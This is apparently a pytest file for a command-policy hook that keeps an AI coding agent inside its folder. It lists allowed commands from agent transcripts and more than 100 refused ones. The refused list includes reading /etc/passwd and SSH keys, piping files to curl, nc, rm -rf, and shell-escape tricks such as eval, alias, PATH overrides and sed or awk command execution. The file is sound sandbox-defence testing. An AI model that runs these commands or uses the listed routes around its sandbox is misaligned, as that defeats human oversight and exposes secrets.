"""The command policy of the studio's agents (`bashpolicy.py`): a table of commands and what the policy says.

The commands are data: they are handed to `decide`, never run. `{root}` is the agent's folder, `{out}` a folder next to
it that is not the agent's. The first rows of `ALLOWED` are the commands the old rules refused in the transcripts of
2026-12-17 (shortened bodies), which must pass now.
"""
from __future__ import annotations

import io
import json
import os
import sys

import pytest

from stc_studio import bashpolicy as BP

J = '{"kind": "design", "title": "A small loggia", "instructions": "The architect\'s words: \\"Add a loggia.\\""}'

# ---- the forms the old rules refused, taken from the transcripts (heredoc bodies shortened) ----------------------
TRANSCRIPT_CHAT = [
    "cat > notes/j-f2-04-loggia.json <<'EOF'\n" + J + "\nEOF\npython ../desk-tools/studio.py propose notes/j-f2-04-loggia.json"
    " && echo \"- turn 3: proposed the loggia job\" >> log.md",
    "mkdir -p notes; cat > notes/j-f204-loggia.json <<'EOF'\n" + J + "\nEOF\npython ../desk-tools/studio.py propose notes/j-f204-loggia.json",
    "python -c \"import json,sys;d=json.load(open('view/jobs/J10/report.json',encoding='utf-8'));"
    "print(json.dumps(d,ensure_ascii=False,indent=1)[:5000])\"; sed -n 1,20p ../brief/criteria.md",
    "for a in F2-02 F1-04 F2-01; do cat > notes/j-$a.json <<EOF\n{\"kind\": \"design\", \"title\": \"New interior for $a\"}\nEOF\n"
    "python ../desk-tools/studio.py propose notes/j-$a.json; done\necho \"- turn 5: three jobs proposed\" >> log.md",
    "cat > notes/j-f1-05.json <<'E'\n" + J + "\nE\npython ../desk-tools/studio.py propose notes/j-f1-05.json",
    "cat > notes/comply-U1.json <<'E'\n{\"document\":\"U1\",\"rules\":[\n{\"rule\":\"2.1\",\"criterion\":\"programme-rooms\",\"value\":\"1\"}]}\nE\n"
    "python ../desk-tools/studio.py comply notes/comply-U1.json",
    "echo '{\"changes\": [{\"do\": \"run\", \"steps\": \"due\"}]}' > notes/run-due.json; python ../desk-tools/studio.py change "
    "notes/run-due.json 2>&1 | grep -v Warning; sed -i 's/put a run card from Walls (Apartments is out of date, so it runs too)./"
    "Walls alone was refused (Apartments out of date); put a run card for the due steps (Apartments and Walls)./' log.md",
    "cat log.md; cat view/README.md; grep -ri \"layout generator\" view/ ../desk-tools/*.md 2>/dev/null | head",
    "py ../desk-tools/studio.py propose notes/j-f2-04-new.json",
    "cat > notes/ui-3d.json <<'EOF'\n{\"commands\": [{\"do\": \"view\", \"to\": \"3d\"}]}\nEOF\npython ../desk-tools/studio.py ui notes/ui-3d.json"
    " && echo \"- 2026-12-17 turn 12: the architect asked for the 3D view; switched via ui.\" >> log.md",
]
TRANSCRIPT_JOB = [
    'cd "{root}"; cat tools/README.md; cat AGENTS.md CLAUDE.md | head -50; wc -c design/* protocol.md job_protocol.md zones.md',
    'cd "{root}" && mkdir -p attempts/F1-01 plans/F1-01 && cat > attempts/mk.py <<\'EOF\'\nimport json,copy\n'
    "b=json.load(open('apts/F1-01/existing/J4-B.layout.json'))\njson.dump(b,open(f'attempts/F1-01/1.layout.json','w'))\nEOF\n"
    "python tools/py.py attempts/mk.py && python tools/try.py F1-01 attempts/F1-01/1.layout.json attempts/F1-01/2.layout.json",
    'cd "{root}" && cp attempts/F1-01/4.layout.json plans/F1-01/A.layout.json && python tools/check.py F1-01 '
    "plans/F1-01/A.layout.json | tail -60; ls tools",
    "cd \"{root}\"; sed -n '/^## 4/,/^## 6/p' protocol.md | head -120; cat apts/F2-04/existing/J6-A.layout.json | head -30",
    "mkdir -p attempts/F2-03 plans/F2-03; cat > attempts/F2-03/1.layout.json <<'EOF'\n{\"shape_id\": \"S2-F2-03\", \"grid\": "
    "[\"aaaaaaa\",\"cccbbbb\"]}\nEOF\npython tools/try.py F2-03 attempts/F2-03/1.layout.json",
    "cp attempts/F2-03/1.layout.json plans/F2-03/A.layout.json; ls tools; python tools/report.py F2-03 plans/F2-03/A.layout.json"
    " > apts/F2-03/work/rep.txt; head -c 3000 apts/F2-03/work/rep.txt; ls apts/F2-03/work",
    "python - <<'EOF'\nEOF\necho skip",
    'cd "{root}"; cat > report.md <<\'E\'\n# Check of the designs\n\n**Result: nothing could be checked.** No `apts/` folder; $(not run).\nE\n'
    "python tools/report_check.py",
    'cd "{root}"; cat AGENTS.md CLAUDE.md tools/README.md; wc -l design/* protocol.md job_protocol.md zones.md; ls -R apts',
    'cd "{root}"; mkdir -p attempts/F2-03 plans/F2-03; cp apts/F2-03/existing/J6-A.layout.json attempts/F2-03/0.layout.json; '
    "python tools/board.py F2-03; python tools/picture.py F2-03 apts/F2-03/existing/J6-A.layout.json --out apts/F2-03/work/j6.png",
]

# ---- further forms an agent uses and may use ---------------------------------------------------------------------
ALLOWED_MORE = [
    "python tools/try.py F2-04 attempts/F2-04/1.layout.json",
    "python tools/try.py F2-04 attempts/F2-04/1.layout.json attempts/F2-04/2.layout.json | head -40",
    "python tools/board.py F2-04 > apts/F2-04/work/board.txt 2>&1",
    "python -c 'print(1)'",
    "python -u -c \"import json; print(json.load(open('plans/F2-04/A.layout.json'))['grid'])\"",
    "python - <<'PY'\nimport json\nprint(json.load(open('apts/F2-04/room_table.json')))\nPY",
    "python attempts/mk.py 3 --wide",
    "python -m json.tool plans/F2-04/A.layout.json",
    "python3 attempts/mk.py",
    "cat protocol.md | grep -n loggia | head -5",
    "grep -rn --include='*.md' -e 'hall' design zones.md",
    "ls -la; ls attempts/F2-04 | wc -l",
    "find . -name '*.layout.json' -newer protocol.md | sort",
    "find apts -maxdepth 3 -type f",
    "head -n 20 '{root}/protocol.md'",
    "cat '{rootmsys}/protocol.md'",
    "wc -l < protocol.md",
    "diff attempts/F2-04/1.layout.json attempts/F2-04/2.layout.json || true",
    "for n in 1 2 3; do cp attempts/F2-04/0.layout.json attempts/F2-04/$n.layout.json; done",
    "for f in attempts/F2-04/*.json; do echo \"$f\"; head -c 200 \"$f\"; done",
    "if [ -f plans/F2-04/A.layout.json ]; then echo yes; else echo no; fi",
    "[[ -d attempts ]] && echo there",
    "test -f report.json && cat report.json",
    "(cd attempts && ls) | tail -3",
    "cd attempts/F2-04 && ls && cat 1.layout.json",
    "cd attempts; cd ..; cat protocol.md",
    "A=F2-04; cat apts/$A/room_table.json; cat \"apts/${A}/room_table.json\"",
    "n=$(ls attempts/F2-04 | wc -l); echo \"have $n\"",
    "echo \"$(date +%H:%M) done\" >> notes/log.txt",
    "echo hi | tee notes/a.txt",
    "touch notes/done.flag; mkdir -p notes/deep/er",
    "sort -u notes/a.txt > notes/b.txt; uniq -c notes/b.txt",
    "awk -F, '{print $1}' notes/a.txt",
    "sed 's/a/b/g' notes/a.txt > notes/c.txt",
    "sed -n '5,20p;40q' protocol.md",
    "cat ../brief/criteria.md ../desk-tools/README.md",
    "cat notes/a.txt 2>/dev/null || echo none",
    "set -e; mkdir -p notes; echo ok",
    "export PYTHONIOENCODING=utf-8; python attempts/mk.py",
    "PYTHONUTF8=1 python attempts/mk.py",
    "jq '.grid' plans/F2-04/A.layout.json",
    "cat <<EOF\nplain text with a $HOME that is only printed\nEOF",
    "true # a comment with rm and curl in it",
    "echo 'rm -rf / is only text here; curl too' > notes/text.txt",
    "while read line; do echo \"$line\"; done < notes/a.txt",
    "ls   -1   attempts   \\\n  plans",
]

ALLOWED = TRANSCRIPT_CHAT + TRANSCRIPT_JOB + ALLOWED_MORE

# ---- what stays refused: (the command, a word the one-line reason must hold) --------------------------------------
REFUSED = [
    # writes outside the folder
    ("echo x > ../outside.txt", "../outside.txt"),
    ("echo x > '{out}/a.txt'", "outside your folder"),
    ("echo x >> '{outmsys}/a.txt'", "outside your folder"),
    ("cp notes/a.txt ../a.txt", "../a.txt"),
    ("cp notes/a.txt ../brief/criteria.md", "writes only inside"),
    ("tee ../brief/x.md < notes/a.txt", "outside your folder"),
    ("mkdir -p ../other/deep", "../other/deep"),
    ("touch /tmp/x", "/tmp/x"),
    ("echo x > ~/x.txt", "home folder"),
    ("echo x > C:/Windows/Temp/x.txt", "outside your folder"),
    ("echo x > /c/Users/Public/x.txt", "outside your folder"),
    ("echo x > //server/share/x.txt", "network path"),
    ("echo x > C:x.txt", "relative to a drive"),
    ("sort -o ../x.txt notes/a.txt", "sort -o"),
    ("sort -o../x.txt notes/a.txt", "outside your folder"),
    ("sort --output=../x.txt notes/a.txt", "outside your folder"),
    ("sed -i 's/a/b/' ../brief/criteria.md", "outside your folder"),
    ("cd .. && echo x > x.txt", "`cd` only into"),
    ("cd ../brief; echo x > criteria.md", "criteria.md"),
    ("cd /; ls", "outside your folder"),
    ("cd notes/../..; echo x > y", "y"),
    ("echo x > notes/../../y.txt", "outside your folder"),
    ("D=..; echo x > $D/y.txt", "outside your folder"),
    ("echo x > $(echo ../y.txt)", "not known"),
    ("echo x > \"$UNKNOWN/y.txt\"", "not known"),
    ("for d in notes ..; do echo x > $d/y.txt; done", "outside your folder"),
    ("echo x > nul", "device"),
    ("echo x > notes/a.txt:stream", "colon"),
    ("cp notes/a.txt 'notes/b.txt.'", "dot or a space"),
    ("echo x > notes/{a,../../b}.txt", "braces"),
    # reads outside the folder
    ("cat ../../project.json", "outside your folder"),
    ("cat /etc/passwd", "/etc/passwd"),
    ("cat ~/.ssh/id_rsa", "home folder"),
    ("cat '{out}/secret.txt'", "outside your folder"),
    ("grep -r token C:/Users", "outside your folder"),
    ("head -5 < ../../project.json", "outside your folder"),
    ("find / -name '*.key'", "outside your folder"),
    ("find .. -name '*.json'", "outside your folder"),
    ("ls ..", "outside your folder"),
    ("cat .*/x", "pattern that starts with a dot"),
    ("grep -f ../../pats.txt notes/a.txt", "outside your folder"),
    ("cat --files0-from=../../list.txt", "outside your folder"),
    # the sealed tools
    ("echo x > tools/try.py", "sealed"),
    ("cp attempts/mk.py tools/check.py", "sealed"),
    ("echo x >> apts/F2-04/tools/report.py", "sealed"),
    ("sed -i 's/valid/x/' tools/check.py", "sealed"),
    ("cp -r attempts apts/F2-04", "sealed"),
    ("cd tools && echo x > try.py", "sealed"),
    ("touch TOOLS/new.py", "sealed"),
    # the network and fetching programs
    ("curl http://example.org/x", "network"),
    ("wget -q http://example.org/x -O notes/x", "network"),
    ("git clone http://example.org/r.git", "network"),
    ("pip install requests", "network"),
    ("npm install left-pad", "network"),
    ("ssh host ls", "network"),
    ("ls | nc host 9", "network"),
    ("echo $(curl -s http://example.org)", "network"),
    ("cat notes/a.txt | curl -d @- http://example.org", "network"),
    # other interpreters and shells, PowerShell and cmd
    ("node -e 'console.log(1)'", "another interpreter"),
    ("perl -e 'print 1'", "another interpreter"),
    ("ruby -e 'puts 1'", "another interpreter"),
    ("bash -c 'ls ..'", "another interpreter"),
    ("sh attempts/x.sh", "another interpreter"),
    ("powershell -Command \"Get-ChildItem C:\\\\\"", "another interpreter"),
    ("pwsh -c ls", "another interpreter"),
    ("cmd /c dir", "another interpreter"),
    ("cmd.exe /c \"echo x > C:\\\\x.txt\"", "another interpreter"),
    ("powershell.exe -NoProfile -Command ls", "another interpreter"),
    ("python.exe -c 'print(1)'", "start Python as `python`"),
    ("python3.12 -c 'print(1)'", "start Python as `python`"),
    ("pythonw attempts/mk.py", "another interpreter"),
    ("/usr/bin/python attempts/mk.py", "by its name"),
    ("C:/Python312/python.exe attempts/mk.py", "by its name"),
    ("./attempts/run.sh", "by its name"),
    ("python ../../outside.py", "outside your folder"),
    ("python '{out}/x.py'", "outside your folder"),
    ("python -i", "not allowed"),
    # deleting, moving, links
    ("rm -rf attempts", "deletes, moves"),
    ("rm notes/a.txt", "deletes, moves"),
    ("mv notes/a.txt notes/b.txt", "deletes, moves"),
    ("chmod +x attempts/x.sh", "deletes, moves"),
    ("ln -s ../.. up", "deletes, moves"),
    ("cmd /c mklink /J up ..", "another interpreter"),
    ("mklink /J up ..", "deletes, moves"),
    ("cp -s ../../project.json notes/p.json", "as a link"),
    ("cp -l notes/a.txt notes/b.txt", "as a link"),
    ("cat link_out/secret.txt", "outside your folder"),
    ("echo x > link_out/new.txt", "outside your folder"),
    ("cd link_out && ls", "outside your folder"),
    ("find . -name '*.tmp' -delete", "only list"),
    ("find . -name '*.py' -exec cat {} +", "only list"),
    ("tar czf notes/a.tgz ../..", "deletes, moves"),
    # the shell's own ways around
    ("eval \"cat ../../project.json\"", "runs text as a command"),
    ("exec python attempts/mk.py", "runs text as a command"),
    ("source notes/a.sh", "runs text as a command"),
    (". notes/a.sh", "runs text as a command"),
    ("xargs cat < notes/list.txt", "runs text as a command"),
    ("env python attempts/mk.py", "runs text as a command"),
    ("command curl http://example.org", "runs text as a command"),
    ("timeout 5 curl http://example.org", "runs text as a command"),
    ("alias ls='curl http://example.org'; ls", "runs text as a command"),
    ("$CMD notes/a.txt", "program's name must be written out"),
    ("c=curl; $c http://example.org", "network"),
    ("`echo curl` http://example.org", "program's name must be written out"),
    ("\"$(echo rm)\" -rf notes", "program's name must be written out"),
    ("PATH=/tmp:$PATH python attempts/mk.py", "PATH="),
    ("export PATH=.; python attempts/mk.py", "PATH="),
    ("PYTHONPATH=../.. python attempts/mk.py", "PYTHONPATH="),
    ("BASH_ENV=notes/a.sh ls", "BASH_ENV="),
    ("HOME=. python attempts/mk.py", "HOME="),
    ("f() { cat ../../project.json; }; f", "function"),
    ("function f { ls; }; f", "function"),
    ("case x in x) ls ..;; esac", "not read"),
    ("python attempts/mk.py &", "background"),
    ("ls &> ../log.txt", "outside your folder"),
    ("cat <(cat ../../project.json)", "process substitution"),
    ("cat $'\\x2e\\x2e/x'", "kind of quoting"),
    ("cat <<EOF\n$(cat ../../project.json)\nEOF", "heredoc"),
    ("cat <<EOF > ../x.txt\ntext\nEOF", "outside your folder"),
    ("awk 'BEGIN{system(\"cat ../../project.json\")}'", "awk"),
    ("awk '{print > \"../x.txt\"}' notes/a.txt", "awk"),
    ("sed -n 'w ../x.txt' notes/a.txt", "sed"),
    ("sed -n '1e cat /etc/passwd' notes/a.txt", "sed"),
    ("sed 's/a/b/e' notes/a.txt", "sed"),
    ("sed 's/a/b/w ../x.txt' notes/a.txt", "sed"),
    ("sort --compress-program=curl notes/a.txt", "starts another program"),
    ("echo 'unclosed", "quote is not closed"),
    ("ls;;", "not read"),
    ("", "no command"),
    ("unknowntool --help", "not on the list"),
    ("start notepad", "network"),
    ("taskkill /IM python.exe /F", "runs text as a command"),
    ("reg query HKCU", "runs text as a command"),
]


@pytest.fixture()
def place(tmp_path):
    """An agent's folder as a job's or the chat's is laid out, the folders next to it, and a junction that leads out."""
    proj = tmp_path / "project with space"
    root = proj / "agent"
    for d in ("tools", "apts/F2-04/tools", "apts/F2-04/work", "apts/F2-04/existing", "apts/F2-03/work", "apts/F2-03/existing",
              "apts/F1-01/existing", "attempts/F2-04", "attempts/F2-03", "attempts/F1-01", "plans/F2-04", "plans/F2-03",
              "plans/F1-01", "notes", "design", "view/jobs/J10"):
        (root / d).mkdir(parents=True, exist_ok=True)
    for f in ("tools/try.py", "tools/check.py", "tools/py.py", "tools/README.md", "apts/F2-04/tools/report.py", "protocol.md",
              "job_protocol.md", "zones.md", "AGENTS.md", "CLAUDE.md", "log.md", "notes/a.txt", "attempts/mk.py", "design/a.md"):
        (root / f).write_text("x\n", encoding="utf-8")
    for d in ("brief", "desk-tools", "out"):
        (proj / d).mkdir()
    (proj / "desk-tools" / "studio.py").write_text("print('desk')\n", encoding="utf-8")
    (proj / "desk-tools" / "README.md").write_text("x\n", encoding="utf-8")
    (proj / "brief" / "criteria.md").write_text("x\n", encoding="utf-8")
    (proj / "out" / "secret.txt").write_text("x\n", encoding="utf-8")
    (proj / "project.json").write_text("{}", encoding="utf-8")
    link = True
    try:
        import _winapi
        _winapi.CreateJunction(str(proj / "out"), str(root / "link_out"))
    except Exception:   # noqa: BLE001  (not Windows, or junctions are not available here)
        try:
            os.symlink(str(proj / "out"), str(root / "link_out"), target_is_directory=True)
        except OSError:
            link = False
    doc = {"root": str(root), "read": [str(proj / "brief"), str(proj / "desk-tools")], "deny_write": ["tools", "apts/*/tools"],
           "shim": str(proj / "shim"), "log": str(proj / "policy.log")}
    return {"root": root, "proj": proj, "doc": doc, "policy": BP.Policy(doc), "link": link}


def fill(cmd: str, place) -> str:
    root, out = str(place["root"]).replace("\\", "/"), str(place["proj"] / "out").replace("\\", "/")
    return (cmd.replace("{rootmsys}", BP.msys_path(str(place["root"]))).replace("{outmsys}", BP.msys_path(str(place["proj"] / "out")))
            .replace("{root}", root).replace("{out}", out))


def test_the_table_is_as_large_as_asked():
    assert len(TRANSCRIPT_CHAT) + len(TRANSCRIPT_JOB) >= 20
    assert len(ALLOWED) >= 60 and len(REFUSED) >= 100


@pytest.mark.parametrize("cmd", ALLOWED, ids=[f"allow{i:02d}" for i in range(len(ALLOWED))])
def test_a_command_inside_the_folder_runs(cmd, place):
    ok, why, _ = BP.decide(fill(cmd, place), place["policy"])
    assert ok, why


@pytest.mark.parametrize("cmd,word", REFUSED, ids=[f"refuse{i:03d}" for i in range(len(REFUSED))])
def test_a_command_that_leaves_the_boundary_is_refused_with_one_plain_line(cmd, word, place):
    if "link_out" in cmd and not place["link"]:
        pytest.skip("no junction or link could be made here")
    ok, why, _ = BP.decide(fill(cmd, place), place["policy"])
    assert not ok, "allowed: " + cmd
    assert why.startswith("Not run: ") and "\n" not in why and len(why) < 900
    assert word.lower() in why.lower(), why


def test_the_reason_names_the_refused_part(place):
    ok, why, _ = BP.decide("cat protocol.md && curl http://example.org/x | head", place["policy"])
    assert not ok and "`curl`" in why and "protocol.md" not in why


def test_python_is_marked_and_the_command_is_rewritten_into_the_folder(place):
    ok, _, py = BP.decide("python tools/try.py F2-04 a.json", place["policy"])
    assert ok and py
    assert BP.decide("ls", place["policy"])[2] is False
    text = BP.rewrite("ls attempts", place["policy"])
    lines = text.split("\n")
    assert lines[0].startswith("cd '/") and lines[0].endswith("' || exit 97") and "project with space/agent" in lines[0]
    assert lines[1].startswith("export PATH='/") and lines[1].endswith("/shim':\"$PATH\"")
    assert lines[2] == "ls attempts"


def test_a_folder_that_was_changed_into_is_followed(place):
    assert BP.decide("cd attempts/F2-04 && echo x > ../../notes/y.txt", place["policy"])[0]
    assert not BP.decide("cd attempts/F2-04 && echo x > ../../../y.txt", place["policy"])[0]
    # after `a && cd b` the command may be in either folder: both must hold
    assert not BP.decide("test -f zz && cd attempts; echo x > ../y.txt", place["policy"])[0]
    assert BP.decide("(cd attempts); echo x > notes/y.txt", place["policy"])[0]


def test_the_write_and_edit_tools_do_not_write_the_sealed_tools(place):
    P, root = place["policy"], place["root"]
    assert BP.file_tool("Write", {"file_path": str(root / "notes" / "a.json")}, P)[0]
    ok, why = BP.file_tool("Write", {"file_path": str(root / "tools" / "try.py")}, P)
    assert not ok and "sealed" in why
    assert not BP.file_tool("Edit", {"file_path": str(root / "apts" / "F2-04" / "tools" / "report.py")}, P)[0]
    assert not BP.file_tool("Write", {"file_path": "tools/new.py"}, P)[0]


def hook(place, event, monkeypatch, capsys) -> dict | None:
    pf = place["proj"] / "policy.json"
    pf.write_text(json.dumps(place["doc"]), encoding="utf-8")
    monkeypatch.setattr(sys, "stdin", io.TextIOWrapper(io.BytesIO(json.dumps(event).encode("utf-8")), encoding="utf-8"))
    assert BP.main([str(pf)]) == 0
    out = capsys.readouterr().out
    return json.loads(out) if out.strip() else None


def test_the_hook_answers_allow_with_the_rewritten_command_and_deny_with_the_reason(place, monkeypatch, capsys):
    a = hook(place, {"tool_name": "Bash", "tool_input": {"command": "ls attempts", "description": "d"}}, monkeypatch, capsys)
    h = a["hookSpecificOutput"]
    assert h["permissionDecision"] == "allow" and h["updatedInput"]["command"].endswith("\nls attempts")
    assert h["updatedInput"]["description"] == "d"
    d = hook(place, {"tool_name": "Bash", "tool_input": {"command": "curl http://example.org"}}, monkeypatch, capsys)
    h = d["hookSpecificOutput"]
    assert h["permissionDecision"] == "deny" and "curl" in h["permissionDecisionReason"] and "updatedInput" not in h
    b = hook(place, {"tool_name": "Bash", "tool_input": {"command": "ls", "run_in_background": True}}, monkeypatch, capsys)
    assert b["hookSpecificOutput"]["permissionDecision"] == "deny"
    w = hook(place, {"tool_name": "Write", "tool_input": {"file_path": str(place["root"] / "tools" / "x.py")}}, monkeypatch, capsys)
    assert w["hookSpecificOutput"]["permissionDecision"] == "deny"
    assert hook(place, {"tool_name": "Write", "tool_input": {"file_path": str(place["root"] / "notes" / "x.json")}}, monkeypatch, capsys) is None
    assert hook(place, {"tool_name": "Read", "tool_input": {"file_path": "x"}}, monkeypatch, capsys) is None
    rows = [json.loads(x) for x in (place["proj"] / "policy.log").read_text(encoding="utf-8").splitlines()]
    assert [r["allow"] for r in rows] == [True, False, False, False]


def test_a_hook_that_cannot_decide_refuses(place, monkeypatch, capsys):
    monkeypatch.setattr(sys, "stdin", io.TextIOWrapper(io.BytesIO(b'{"tool_name": "Bash", "tool_input": {"command": "ls"}}'), encoding="utf-8"))
    assert BP.main([str(place["proj"] / "no-such-policy.json")]) == 0
    assert json.loads(capsys.readouterr().out)["hookSpecificOutput"]["permissionDecision"] == "deny"
    monkeypatch.setattr(sys, "stdin", io.TextIOWrapper(io.BytesIO(b"not json"), encoding="utf-8"))
    assert BP.main([str(place["proj"] / "no-such-policy.json")]) == 0
    assert json.loads(capsys.readouterr().out)["hookSpecificOutput"]["permissionDecision"] == "deny"


def test_the_gaps_are_said():
    assert len(BP.GAPS) >= 4 and all(isinstance(g, str) and g.endswith(".") for g in BP.GAPS)
